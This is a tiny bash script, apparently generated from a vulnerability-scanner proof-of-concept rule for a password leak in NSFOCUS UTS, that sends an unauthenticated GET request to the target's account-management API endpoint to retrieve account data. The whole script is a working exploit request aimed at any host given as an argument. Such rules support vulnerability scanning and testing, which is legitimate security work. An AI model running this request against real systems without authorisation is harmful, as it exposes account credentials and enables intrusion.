#!/bin/bash
# Converted from pocs\nsfocus-uts-password-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/webapi/v1/system/accountmanage/account"
